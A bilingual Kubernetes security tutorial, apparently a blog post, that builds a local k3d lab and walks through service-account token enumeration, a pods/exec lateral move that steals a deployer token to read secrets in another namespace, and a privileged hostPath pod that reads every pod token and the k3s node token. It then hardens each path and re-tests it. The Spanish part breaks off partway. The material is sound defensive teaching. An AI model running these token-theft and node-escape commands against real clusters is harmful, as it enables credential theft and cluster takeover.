%{
  title: "Breaking and Defending Kubernetes: Attacking Your Own Cluster",
  author: "Gabriel Garrido",
  description: "The first article in a hands-on security series. We build a throwaway k3d lab we own and walk three real Kubernetes attacks end to end: service account token abuse, RBAC mistakes that become lateral movement, and privileged pods that own the node. Then we fix each one and prove the fix...",
  tags: ~w(kubernetes security rbac k3d beginners),
  published: true,
  image: "cybersecurity.webp",
  sponsored: false,
  video: "",
  lang: "en"
}
---

##### **Introduction**
This is the first article in a series called "Breaking and Defending Kubernetes." The idea is simple:
to defend a cluster well, it helps to attack one first. We are going to play both sides. We break
something, we watch it work, and then we fix it and prove the fix actually holds. No hand-waving, no
"you should probably enable X." Every command in this series runs against a lab, and every fix gets
tested against the same attack that beat it.

<br />

Everything we do here is offensive, so read this first: **we only ever touch a throwaway cluster that
we own**. In this article that is a local [k3d](https://k3d.io) cluster running on your laptop, with
fake data and nothing exposed to the internet. Running any of this against infrastructure you do not
own is both pointless and illegal. The whole point is to build the muscle memory safely, on a cluster
you can delete at the end with a single command.

<br />

This series assumes you already know the basics of Kubernetes and RBAC. If you want the fundamentals
first, read [Kubernetes RBAC deep dive](/blog/rbac-deep-dive) for how authorization works at the API
level, and [The Hidden Dangers of Overprivileged Operators](/blog/the-hidden-dangers-of-overprivileged-kubernetes-operators)
for a closely related real-world mistake. On the defensive side, the
[SRE Security as Code](/blog/sre-security-as-code) article is the policy-and-automation companion to
everything we harden by hand here.

<br />

Let's get into it.

<br />

##### **What we are going to break**
We are going to attack a small cluster the way an attacker would after getting a foothold in one
pod. That foothold is the realistic starting point: a web application has a remote code execution
bug, or a leaked dependency, or an SSRF, and now someone is running commands inside one of your
containers. They do not have your kubeconfig. They have a shell in a pod. The question this article
answers is: how far can they get from there, and what stops them?

<br />

We will cover three attacks, in order of how often they actually work:

<br />

> * **The token every pod carries**: by default, Kubernetes mounts a service account token into every pod. We will use it to talk to the API server and enumerate exactly what that pod is allowed to do.
> * **RBAC mistakes that become lateral movement**: a Role that looks reasonable in review (`exec` into pods, read secrets) turns into a path to steal a more privileged account's token and read secrets in another namespace.
> * **Privileged pods own the node**: a pod with `privileged: true`, `hostPID`, and a `hostPath` mount of `/` is not isolated from the node at all. We will step onto the host and read every other pod's token off the disk.

<br />

Then we fix each one and re-run the exact same attack to prove it is dead.

<br />

##### **Building the lab**
You need Docker and `kubectl`. We will pin every version so your output matches mine. This was all
run against k3d v5.8.3, which ships k3s v1.31.5, with kubectl v1.37. k3d runs a real Kubernetes
distribution (k3s) inside Docker containers, which makes it perfect for a disposable security lab:
one command up, one command gone.

<br />

First, grab a pinned k3d binary (adjust the version if you are reading this later, but then expect
small differences in output):

<br />

```bash
# Download a pinned k3d into a local bin/ (no system-wide install)
mkdir -p ~/bdk-lab/bin
curl -fsSL -o ~/bdk-lab/bin/k3d \
  https://github.com/k3d-io/k3d/releases/download/v5.8.3/k3d-linux-amd64
chmod +x ~/bdk-lab/bin/k3d
~/bdk-lab/bin/k3d version
```

<br />

```plaintext
k3d version v5.8.3
k3s version v1.31.5-k3s1 (default)
```

<br />

**Step 1: Create the cluster**

<br />

We create a single-node cluster, disable the built-in load balancer and Traefik (we do not need
them), and keep the kubeconfig in a local file so this lab never touches your real `~/.kube/config`:

<br />

```bash
export KUBECONFIG=~/bdk-lab/kubeconfig
~/bdk-lab/bin/k3d cluster create bdk-lab \
  --servers 1 --agents 0 --no-lb \
  --k3s-arg "--disable=traefik@server:0" \
  --kubeconfig-update-default=false \
  --kubeconfig-switch-context=false
~/bdk-lab/bin/k3d kubeconfig get bdk-lab > ~/bdk-lab/kubeconfig
kubectl get nodes
```

<br />

```plaintext
NAME                   STATUS   ROLES                  AGE   VERSION
k3d-bdk-lab-server-0   Ready    control-plane,master   2s    v1.31.5+k3s1
```

<br />

**Step 2: Set up the scenario**

<br />

Now we create the thing we will attack. Picture a tiny online shop. There is a `shop` namespace with
a web frontend, and a separate `payments` namespace that holds the real secrets: a database password
and a Stripe key. The two namespaces exist precisely so we can ask the interesting question later:
can an attacker in `shop` reach the secrets in `payments`?

<br />

Note the secret values. They are obvious placeholders on purpose. Never put real credentials in a
manifest, not even in a lab.

<br />

```yaml
# 01-lab-setup.yaml
apiVersion: v1
kind: Namespace
metadata:
  name: shop
---
apiVersion: v1
kind: Namespace
metadata:
  name: payments
---
apiVersion: v1
kind: Secret
metadata:
  name: db-credentials
  namespace: payments
type: Opaque
stringData:
  username: payments_app
  password: PLACEHOLDER_DB_PASSWORD
---
apiVersion: v1
kind: Secret
metadata:
  name: stripe-key
  namespace: payments
type: Opaque
stringData:
  key: PLACEHOLDER_stripe_live_key
```

<br />

Next, the web frontend and its service account. Here is the first mistake, and it is a common one. The
`web` Role grants read access to `secrets` and the ability to `create` on `pods/exec`. Both look
harmless in a code review. "It needs to read its own config secret." "It needs to exec for a health
debug endpoint." Keep an eye on those two lines.

<br />

```yaml
# 01-lab-setup.yaml (continued)
apiVersion: v1
kind: ServiceAccount
metadata:
  name: web
  namespace: shop
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: web
  namespace: shop
rules:
  - apiGroups: [""]
    resources: ["pods", "configmaps", "secrets"]
    verbs: ["get", "list", "watch"]
  - apiGroups: [""]
    resources: ["pods/exec"]      # looks innocent, is not
    verbs: ["create"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: web
  namespace: shop
subjects:
  - kind: ServiceAccount
    name: web
    namespace: shop
roleRef:
  kind: Role
  name: web
  apiGroup: rbac.authorization.k8s.io
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: web}
  template:
    metadata:
      labels: {app: web}
    spec:
      serviceAccountName: web
      containers:
        - name: web
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
```

<br />

The `web` container is just `curl` sleeping forever. That stands in for your compromised application:
a place to run commands from, with `curl` available to talk to the API. Apply it:

<br />

```bash
kubectl apply -f 01-lab-setup.yaml
kubectl -n shop rollout status deploy/web --timeout=90s
```

<br />

```plaintext
namespace/shop created
namespace/payments created
secret/db-credentials created
secret/stripe-key created
serviceaccount/web created
role.rbac.authorization.k8s.io/web created
rolebinding.rbac.authorization.k8s.io/web created
deployment.apps/web created
deployment "web" successfully rolled out
```

<br />

**Step 3: Add the account the attacker will actually want**

<br />

One more piece. In the same `shop` namespace we deploy a CI "deployer" pod. Its service account is
bound to a ClusterRole that can read secrets cluster-wide. This is the other classic mistake: someone
was debugging a broken pipeline, the deployer kept failing with permission errors, and to make it
work they granted it broad secret read "just for now." It never got walked back.

<br />

```yaml
# 02-deployer.yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: deployer
  namespace: shop
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: deployer
rules:
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get", "list"]     # cluster-wide. every secret, every namespace.
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: deployer
subjects:
  - kind: ServiceAccount
    name: deployer
    namespace: shop
roleRef:
  kind: ClusterRole
  name: deployer
  apiGroup: rbac.authorization.k8s.io
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: deployer
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: deployer}
  template:
    metadata:
      labels: {app: deployer}
    spec:
      serviceAccountName: deployer
      containers:
        - name: deployer
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
```

<br />

```bash
kubectl apply -f 02-deployer.yaml
kubectl -n shop rollout status deploy/deployer --timeout=90s
```

<br />

The lab is ready. We have a compromised web pod, an over-privileged deployer pod sitting next to it,
and the secrets we want two namespaces away. Time to attack.

<br />

##### **Attack 1: the token every pod carries**
Let's step into the web pod, the way an attacker would after popping the app. From now on, the shell
prompt is inside the container.

<br />

```bash
POD=$(kubectl -n shop get pod -l app=web -o jsonpath='{.items[0].metadata.name}')
kubectl -n shop exec -it $POD -- sh
```

<br />

The first thing any attacker checks is whether a service account token was mounted. By default, it
was:

<br />

```bash
ls -l /var/run/secrets/kubernetes.io/serviceaccount/
```

<br />

```plaintext
lrwxrwxrwx 1 root root 13 ca.crt    -> ..data/ca.crt
lrwxrwxrwx 1 root root 16 namespace -> ..data/namespace
lrwxrwxrwx 1 root root 12 token     -> ..data/token
```

<br />

There it is: a bearer token, the API server's CA certificate, and the namespace, all handed to the
container for free. That token authenticates as `system:serviceaccount:shop:web`. The attacker does
not need your kubeconfig. They have a credential already.

<br />

The smartest first move is not to start poking at random endpoints. It is to ask the API server
politely what this token is allowed to do. Kubernetes has an endpoint exactly for that,
`SelfSubjectRulesReview`, which is what `kubectl auth can-i --list` calls under the hood. From inside
the pod, with nothing but `curl`:

<br />

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
API=https://kubernetes.default.svc

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST $API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\",\"spec\":{\"namespace\":\"$NS\"}}" \
  | jq -r '.status.resourceRules[] | "\(.verbs) \(.resources)"'
```

<br />

```plaintext
["create"] ["selfsubjectaccessreviews","selfsubjectrulesreviews"]
["create"] ["selfsubjectreviews"]
["get","list","watch"] ["pods","configmaps","secrets"]
["create"] ["pods/exec"]
```

<br />

In one call, the attacker now has a map of everything the `web` token can do in its namespace: read
pods, configmaps and secrets, and create `pods/exec`. The first two lines are the self-review
endpoints every token can call. The last two are the mistakes from our manifest, and the attacker can
read them as clearly as we can.

<br />

This is the single most important habit to understand as a defender: **the token in the pod is an
enumeration tool for the attacker.** Whatever you grant a workload, you are granting to whoever
compromises that workload, and they can list it in one request. Least privilege is not a
nice-to-have; it is the size of your blast radius, written down.

<br />

##### **Attack 2: RBAC mistakes that become lateral movement**
The `web` token can read secrets, but only in its own namespace. The secrets we actually want live in
`payments`. Let's confirm the namespace boundary holds by trying the direct read from the web pod:

<br />

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
  --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $API/api/v1/namespaces/payments/secrets
```

<br />

```plaintext
403
```

<br />

Good. A namespaced Role only grants inside its namespace, and that is working exactly as designed. A
lot of people stop here and conclude the cluster is fine. It is not, because of that second mistake:
`pods/exec`.

<br />

The `web` token can create an exec session into any pod in `shop`, and sitting right next to it is the
`deployer` pod, whose token can read secrets cluster-wide. The attacker does not need to break the
namespace boundary. They just borrow a more powerful identity that is one `exec` away.

<br />

```bash
# still inside the web pod, but this is exactly what pods/exec authorizes:
# jump into the deployer pod and read its mounted token
DEP=deployer-xxxxxxxxxx-yyyyy   # from: kubectl -n shop get pods
kubectl -n shop exec $DEP -- cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

<br />

That one command is the whole lateral move. `pods/exec` is not a read-only convenience; it is the
ability to run arbitrary commands as any pod in the namespace, which means inheriting that pod's
identity. Now the attacker holds the deployer's token, and the deployer can read secrets anywhere:

<br />

```bash
STOLEN=<the deployer token from the previous command>

curl -s --cacert $CACERT -H "Authorization: Bearer $STOLEN" \
  $API/api/v1/namespaces/payments/secrets/stripe-key \
  | jq -r '.data.key' | base64 -d
```

<br />

```plaintext
PLACEHOLDER_stripe_live_key
```

<br />

The `payments` secret that returned `403` to the `web` token comes straight out when asked with the
`deployer` token. The namespace boundary never broke. We walked around it, through a pod that had too
much power and an account that was allowed to step into it.

<br />

One detail worth internalizing while we have the stolen token in hand. People assume these tokens are
short-lived, so theft is a brief window. Let's check the actual expiry by decoding the JWT payload:

<br />

```bash
echo "$STOLEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq '{exp, iat}'
```

<br />

```plaintext
{
  "exp": 1828151361,
  "iat": 1796615361
}
```

<br />

That is `exp - iat = 31536000` seconds. One year. By default the API server runs with
`--service-account-extend-token-expiration` enabled, which stretches bound token lifetimes to a year
for backwards compatibility. The token is still bound to the pod and is invalidated if the pod is
deleted, but as long as that pod runs, a stolen token is good for a very long time. Theft is not a
brief window at all.

<br />

> Common mistakes this attack relies on, all of which showed up in one small manifest:
>
> * **`pods/exec` treated as read-only.** It is remote code execution as another identity. Grant it almost never, and never together with a wide binding.
> * **A CI account with cluster-wide secret read.** The deployer only ever deploys to `shop`, but its ClusterRole reads every secret in the cluster.
> * **Two weak accounts in the same namespace.** Neither is dangerous alone. Put them side by side and one becomes a ladder to the other.

<br />

##### **Attack 3: privileged pods own the node**
The first two attacks stayed inside the API. This one leaves it. If an attacker can create pods (a
foothold with `create` on pods, or a compromised CI account that deploys), and nothing stops a
privileged pod, then the cluster's isolation is a suggestion.

<br />

Here is a pod that asks for everything: `privileged: true`, the host PID namespace, and a `hostPath`
mount of the node's entire root filesystem at `/host`.

<br />

```yaml
# 03-privesc-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: debug-tools
  namespace: shop
spec:
  hostPID: true
  containers:
    - name: tools
      image: alpine:3.21
      command: ["sleep", "infinity"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
```

<br />

On a cluster with no admission control, this is accepted without complaint:

<br />

```bash
kubectl apply -f 03-privesc-pod.yaml
kubectl -n shop wait --for=condition=Ready pod/debug-tools --timeout=60s
```

<br />

```plaintext
pod/debug-tools created
pod/debug-tools condition met
```

<br />

That `hostPath: /` mount means the container can read and write the node's entire filesystem. And the
node's filesystem holds the kubelet's directory, which holds the mounted service account token of
**every pod on that node**:

<br />

```bash
kubectl -n shop exec debug-tools -- sh -c \
  'ls /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token | head -5; \
   echo ---; \
   ls /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/*/token | wc -l'
```

<br />

```plaintext
/host/var/lib/kubelet/pods/346f7ed9-.../kube-api-access-lx756/token
/host/var/lib/kubelet/pods/35fcf3ad-.../kube-api-access-vjs4h/token
/host/var/lib/kubelet/pods/a1abb160-.../kube-api-access-gxvj8/token
/host/var/lib/kubelet/pods/a7dffa71-.../kube-api-access-lxjn4/token
/host/var/lib/kubelet/pods/e2b1936f-.../kube-api-access-z9smf/token
---
6
```

<br />

Every token for every pod on the node, readable from one container. The deployer's token we worked so
hard to `exec` for in Attack 2 is just sitting in this list. And on a single-node k3s cluster, the
control plane's own secrets are on the same disk:

<br />

```bash
kubectl -n shop exec debug-tools -- cat /host/var/lib/rancher/k3s/server/node-token
```

<br />

```plaintext
K102afc1aba2f3...
```

<br />

That is the k3s node token. With it, an attacker can join a node to the cluster, and from the same
host filesystem they can reach the cluster CA keys and mint credentials for anyone. At this point it
is not a compromised pod anymore; it is a compromised cluster. A privileged pod with a host mount is
not "a container with extra permissions." It is root on the node with extra steps.

<br />

##### **Fixing it, and proving the fix**
Now the other half. We will apply one fix per attack and immediately re-run the attack that beat us.
A fix you have not tested against the real attack is a hope, not a control.

<br />

**Fix 3 first: stop privileged pods with Pod Security Admission**

<br />

We start here because it is the highest-leverage change and it needs no code. Pod Security Admission
is built into Kubernetes. Labelling a namespace `enforce: restricted` makes the API server reject any
pod that does not meet the restricted profile, which forbids privileged containers, host namespaces,
and `hostPath` mounts, exactly the things Attack 3 needed.

<br />

```bash
kubectl label namespace shop \
  pod-security.kubernetes.io/enforce=restricted \
  pod-security.kubernetes.io/enforce-version=latest --overwrite
```

<br />

```plaintext
Warning: existing pods in namespace "shop" violate the new PodSecurity enforce level "restricted:latest"
Warning: debug-tools: host namespaces, privileged, allowPrivilegeEscalation != false, ...
namespace/shop labeled
```

<br />

Note the warning: labelling does not kill pods that are already running (Attack 3's pod survives until
you delete it), but every new pod is now checked. Re-run the exact attack from Attack 3:

<br />

```bash
kubectl apply -f 03-privesc-pod.yaml
```

<br />

```plaintext
Error from server (Forbidden): error when creating "03-privesc-pod.yaml": pods "debug-tools"
is forbidden: violates PodSecurity "restricted:latest": host namespaces (hostPID=true),
privileged (container "tools" must not set securityContext.privileged=true),
allowPrivilegeEscalation != false (...), restricted volume types (volume "host" uses
restricted volume type "hostPath"), runAsNonRoot != true (...), seccompProfile (...)
```

<br />

The attack that gave us the node now gives us a rejection that names every rule it broke. This one
label closes the entire class of "privileged pod owns the node" in the namespace.

<br />

**Fix 2: scope the Role down to what the workload actually needs**

<br />

The `web` Role had `secrets` read and `pods/exec`. The web frontend needs neither. It reads one
configmap. So the Role should grant exactly that and nothing else:

<br />

```yaml
# 04-web-role-fixed.yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: web
  namespace: shop
rules:
  - apiGroups: [""]
    resources: ["configmaps"]
    verbs: ["get", "list", "watch"]
```

<br />

```bash
kubectl apply -f 04-web-role-fixed.yaml
kubectl -n shop auth can-i create pods/exec --as=system:serviceaccount:shop:web
kubectl -n shop auth can-i list secrets   --as=system:serviceaccount:shop:web
```

<br />

```plaintext
no
no
```

<br />

The lateral move in Attack 2 depended entirely on `pods/exec`. With the Role scoped down, the web
token can no longer exec into the deployer pod, and the escalation chain is cut at the first link.
Notice we used `kubectl auth can-i --as=...` to verify, the same enumeration the attacker ran, turned
into a test. This is worth building into CI: assert what each service account can and cannot do.

<br />

While we are here, the deployer's cluster-wide secret read should become a namespaced Role too. If it
only deploys to `shop`, a `Role` in `shop` is all it ever needed, and the ClusterRoleBinding should
be deleted. The principle is the same one from the
[overprivileged operators](/blog/the-hidden-dangers-of-overprivileged-kubernetes-operators) article:
prefer a namespaced `Role` over a `ClusterRole` every single time you can.

<br />

**Fix 1: do not mount a token the workload does not use**

<br />

The web frontend never calls the Kubernetes API. So it should not have a token at all. You turn the
automount off on the pod (or the service account), and while we are redeploying, we make the pod
meet the restricted profile we just started enforcing:

<br />

```yaml
# 05-web-hardened.yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: web}
  template:
    metadata:
      labels: {app: web}
    spec:
      serviceAccountName: web
      automountServiceAccountToken: false   # no token in the pod
      containers:
        - name: web
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
          securityContext:
            runAsNonRoot: true
            runAsUser: 1000
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities: {drop: ["ALL"]}
            seccompProfile: {type: RuntimeDefault}
```

<br />

```bash
kubectl apply -f 05-web-hardened.yaml
kubectl -n shop rollout status deploy/web --timeout=90s
POD=$(kubectl -n shop get pod -l app=web -o jsonpath='{.items[0].metadata.name}')
kubectl -n shop exec $POD -- ls /var/run/secrets/kubernetes.io/serviceaccount/
```

<br />

```plaintext
ls: /var/run/secrets/kubernetes.io/serviceaccount/: No such file or directory
command terminated with exit code 1
```

<br />

Attack 1 started by listing that directory. Now there is nothing to list. A compromised web pod has
no Kubernetes credential to enumerate, no token to present, and because the pod also meets the
restricted profile, it cannot become the privileged pod from Attack 3 either. The foothold is still a
foothold, but it is a dead end.

<br />

##### **The defender's checklist**
Everything above collapses into a short list you can apply to any namespace today. It is ordered by
impact for effort, so start at the top.

<br />

> * **1. Enforce Pod Security Admission `restricted`** at the namespace level. One label closes privileged pods, host namespaces, and host mounts. Start in `warn` mode to see what breaks, then switch to `enforce`.
> * **2. Turn off token automount** for every workload that does not call the Kubernetes API. Set `automountServiceAccountToken: false` on the pod or the service account.
> * **3. Never grant `pods/exec`, `pods/attach`, or `pods/ephemeralcontainers`** to a workload. They are remote code execution as any pod in the namespace.
> * **4. Prefer `Role` over `ClusterRole`.** Cluster-wide secret read is almost never what a workload needs. Scope to the namespace it actually touches.
> * **5. Treat `secrets` list/get as a privileged grant.** Audit who has it with `kubectl auth can-i --list --as=system:serviceaccount:<ns>:<name>`.
> * **6. Assert permissions in CI.** The same `auth can-i` checks we used to prove the fixes make a great test suite. If a service account gains `pods/exec` or cluster secret read, fail the build.

<br />

Attacks 1 and 2 are pure RBAC: they are stopped by granting less. Attack 3 is isolation: it is stopped
by admission control. You need both. RBAC decides what a pod can ask the API for; Pod Security decides
what a pod can do to the node. An attacker will try whichever one you forgot.

<br />

##### **Try it yourself**
Here is the defensive half as a quick drill: enumerate what the `web` service account can do, spot the
dangerous grant, lock it down, and prove it is gone. Same commands we ran above.

<div id="ch-bdk-rbac-lockdown" phx-hook="Challenge" phx-update="ignore" data-challenge="bdk-rbac-lockdown" data-mode="scripted"></div>

<br />

##### **Teardown**
This is the part people skip and regret. The lab has a privileged pod, over-broad RBAC, and secrets in
it. Delete the whole cluster when you are done. k3d makes it one command, and because every container
lives inside that cluster, this leaves nothing behind:

<br />

```bash
~/bdk-lab/bin/k3d cluster delete bdk-lab
```

<br />

```plaintext
INFO[0000] Deleting cluster 'bdk-lab'
INFO[0002] Deleting cluster network 'k3d-bdk-lab'
INFO[0002] Successfully deleted cluster bdk-lab!
```

<br />

If you want to keep the lab around for the next article, that is fine too, just remember it is a
deliberately insecure cluster and should never be reachable from anything but your laptop.

<br />

##### **Closing notes**
In this article we built a throwaway k3d cluster and attacked it the way someone would after
compromising a single pod. We used the automounted service account token to enumerate our own
permissions, turned a `pods/exec` grant into stealing a more privileged account's token and reading
secrets in another namespace, and used a privileged host-mounting pod to read every token on the node
and the k3s node token itself. Then we closed each path with Pod Security Admission, a scoped Role, and
turning off token automount, and we re-ran every attack to prove the fix held.

<br />

The thread running through all three is the same: a compromised pod inherits exactly what you granted
the workload, no more and no less. Attacking your own cluster is the fastest way to feel the weight of
each grant, because you watch it turn into access in real time.

<br />

In the next article we will leave these same attacks running and switch sides completely. We will turn
on API server audit logging, deploy Falco, and wire both into Loki and Grafana, then replay every
attack from this article and see which ones we can actually detect, and which ones slip by quietly.

<br />

Hope you found this useful and enjoyed reading it, until next time!

<br />

##### **Errata**
If you spot any error or have any suggestion, please send me a message so it gets fixed.

Also, you can check the source code and changes in the [sources here](https://github.com/kainlite/tr)

<br />

---lang---
%{
  title: "Rompiendo y Defendiendo Kubernetes: Atacando tu Propio Cluster",
  author: "Gabriel Garrido",
  description: "El primer articulo de una serie de seguridad hands-on. Armamos un lab descartable de k3d que es nuestro y recorremos tres ataques reales de Kubernetes de punta a punta: abuso del token de service account, errores de RBAC que se vuelven movimiento lateral, y pods privilegiados que se adueñan del nodo. Despues arreglamos cada uno y probamos el arreglo...",
  tags: ~w(kubernetes security rbac k3d beginners),
  published: true,
  image: "cybersecurity.webp",
  sponsored: false,
  video: "",
  lang: "es"
}
---

##### **Introducción**
Este es el primer artículo de una serie llamada "Rompiendo y Defendiendo Kubernetes." La idea es
simple: para defender bien un cluster, ayuda atacar uno primero. Vamos a jugar de los dos lados.
Rompemos algo, lo vemos funcionar, y después lo arreglamos y probamos que el arreglo realmente
aguanta. Nada de hand-waving, nada de "capaz deberías activar X." Cada comando de esta serie corre
contra un lab, y cada arreglo se prueba contra el mismo ataque que lo venció.

<br />

Todo lo que hacemos acá es ofensivo, así que leé esto primero: **solo tocamos un cluster descartable
que es nuestro**. En este artículo eso es un cluster local de [k3d](https://k3d.io) corriendo en tu
laptop, con datos falsos y nada expuesto a internet. Correr cualquier cosa de esto contra
infraestructura que no es tuya es inútil e ilegal. Todo el punto es construir la memoria muscular de
forma segura, en un cluster que podés borrar al final con un solo comando.

<br />

Esta serie asume que ya conocés lo básico de Kubernetes y RBAC. Si querés los fundamentos primero, leé
[Kubernetes RBAC a fondo](/blog/rbac-deep-dive) para ver cómo funciona la autorización a nivel de API, y
[Los Peligros Ocultos de los Operadores con Permisos Excesivos](/blog/the-hidden-dangers-of-overprivileged-kubernetes-operators)
para un error del mundo real muy relacionado. Del lado defensivo, el artículo de
[SRE Seguridad como Código](/blog/sre-security-as-code) es el complemento de políticas y automatización
de todo lo que acá endurecemos a mano.

<br />

Vamos a meternos de lleno.

<br />

##### **Qué vamos a romper**
Vamos a atacar un cluster chico de la forma en que lo haría un atacante después de conseguir un punto
de apoyo en un pod. Ese punto de apoyo es el escenario realista: una aplicación web tiene un bug de
ejecución remota de código, o una dependencia comprometida, o un SSRF, y ahora alguien está corriendo
comandos dentro de uno de tus contenedores. No tiene tu kubeconfig. Tiene una shell en un pod. La
pregunta que responde este artículo es: ¿hasta dónde puede llegar desde ahí, y qué lo frena?

<br />

Vamos a cubrir tres ataques, ordenados por qué tan seguido funcionan de verdad:

<br />

> * **El token que todo pod lleva**: por defecto, Kubernetes monta un token de service account en cada pod. Lo vamos a usar para hablar con el API server y enumerar exactamente qué tiene permitido hacer ese pod.
> * **Errores de RBAC que se vuelven movimiento lateral**: un Role que parece razonable en una revisión (`exec` a pods, leer secrets) se convierte en un camino para robar el token de una cuenta más privilegiada y leer secrets en otro namespace.
> * **Los pods privilegiados se adueñan del nodo**: un pod con `privileged: true`, `hostPID` y un mount `hostPath` de `/` no está aislado del nodo para nada. Vamos a pisar el host y leer el token de todos los demás pods desde el disco.

<br />

Después arreglamos cada uno y volvemos a correr exactamente el mismo ataque para probar que está
muerto.

<br />

##### **Armando el lab**
Necesitás Docker y `kubectl`. Vamos a pinear cada versión para que tu salida coincida con la mía. Todo
esto se corrió contra k3d v5.8.3, que trae k3s v1.31.5, con kubectl v1.37. k3d corre una distribución
real de Kubernetes (k3s) dentro de contenedores Docker, lo que lo hace perfecto para un lab de
seguridad descartable: un comando para levantarlo, un comando para que desaparezca.

<br />

Primero, bajá un binario de k3d pineado (ajustá la versión si estás leyendo esto más tarde, pero
entonces esperá pequeñas diferencias en la salida):

<br />

```bash
# Bajar un k3d pineado a un bin/ local (sin instalar a nivel de sistema)
mkdir -p ~/bdk-lab/bin
curl -fsSL -o ~/bdk-lab/bin/k3d \
  https://github.com/k3d-io/k3d/releases/download/v5.8.3/k3d-linux-amd64
chmod +x ~/bdk-lab/bin/k3d
~/bdk-lab/bin/k3d version
```

<br />

```plaintext
k3d version v5.8.3
k3s version v1.31.5-k3s1 (default)
```

<br />

**Paso 1: Crear el cluster**

<br />

Creamos un cluster de un solo nodo, deshabilitamos el load balancer incluido y Traefik (no los
necesitamos), y guardamos el kubeconfig en un archivo local para que este lab nunca toque tu
`~/.kube/config` real:

<br />

```bash
export KUBECONFIG=~/bdk-lab/kubeconfig
~/bdk-lab/bin/k3d cluster create bdk-lab \
  --servers 1 --agents 0 --no-lb \
  --k3s-arg "--disable=traefik@server:0" \
  --kubeconfig-update-default=false \
  --kubeconfig-switch-context=false
~/bdk-lab/bin/k3d kubeconfig get bdk-lab > ~/bdk-lab/kubeconfig
kubectl get nodes
```

<br />

```plaintext
NAME                   STATUS   ROLES                  AGE   VERSION
k3d-bdk-lab-server-0   Ready    control-plane,master   2s    v1.31.5+k3s1
```

<br />

**Paso 2: Montar el escenario**

<br />

Ahora creamos lo que vamos a atacar. Imaginate una tiendita online. Hay un namespace `shop` con un
frontend web, y un namespace aparte `payments` que guarda los secrets de verdad: una contraseña de
base de datos y una key de Stripe. Los dos namespaces existen justamente para poder hacernos la
pregunta interesante más adelante: ¿puede un atacante en `shop` alcanzar los secrets en `payments`?

<br />

Fijate en los valores de los secrets. Son placeholders obvios a propósito. Nunca pongas credenciales
reales en un manifiesto, ni siquiera en un lab.

<br />

```yaml
# 01-lab-setup.yaml
apiVersion: v1
kind: Namespace
metadata:
  name: shop
---
apiVersion: v1
kind: Namespace
metadata:
  name: payments
---
apiVersion: v1
kind: Secret
metadata:
  name: db-credentials
  namespace: payments
type: Opaque
stringData:
  username: payments_app
  password: PLACEHOLDER_DB_PASSWORD
---
apiVersion: v1
kind: Secret
metadata:
  name: stripe-key
  namespace: payments
type: Opaque
stringData:
  key: PLACEHOLDER_stripe_live_key
```

<br />

Después, el frontend web y su service account. Acá está el primer error, y es uno común. El Role `web`
otorga acceso de lectura a `secrets` y la capacidad de `create` sobre `pods/exec`. Los dos parecen
inofensivos en una revisión de código. "Necesita leer su propio secret de configuración." "Necesita
exec para un endpoint de debug de salud." Tené un ojo en esas dos líneas.

<br />

```yaml
# 01-lab-setup.yaml (continuación)
apiVersion: v1
kind: ServiceAccount
metadata:
  name: web
  namespace: shop
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: web
  namespace: shop
rules:
  - apiGroups: [""]
    resources: ["pods", "configmaps", "secrets"]
    verbs: ["get", "list", "watch"]
  - apiGroups: [""]
    resources: ["pods/exec"]      # parece inocente, no lo es
    verbs: ["create"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: web
  namespace: shop
subjects:
  - kind: ServiceAccount
    name: web
    namespace: shop
roleRef:
  kind: Role
  name: web
  apiGroup: rbac.authorization.k8s.io
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
  namespace: shop
spec:
  replicas: 1
  selector:
    matchLabels: {app: web}
  template:
    metadata:
      labels: {app: web}
    spec:
      serviceAccountName: web
      containers:
        - name: web
          image: curlimages/curl:8.11.1
          command: ["sleep", "infinity"]
```

<br />

El contenedor `web` es apenas `curl` durmiendo para siempre. Eso representa tu aplicación comprometida:
un lugar desde donde correr comandos, con `curl` disponible para hablar con la API. Aplicalo:

<br />

```bash
kubectl apply -f 01-lab-setup.yaml
kubectl -n shop rollout status deploy/web --timeout=90s
```

<br />

```plaintext
namespace/shop created
namespace/payments created
secret/db-credentials created
secret/stripe-key created
serviceaccount/web created
role.rbac.authorization.k8s.io/web created
rolebinding.rbac.authorization.k8s.io/web created
deployment.apps/web created
deployment "web" successfully rolled out
```

<br />

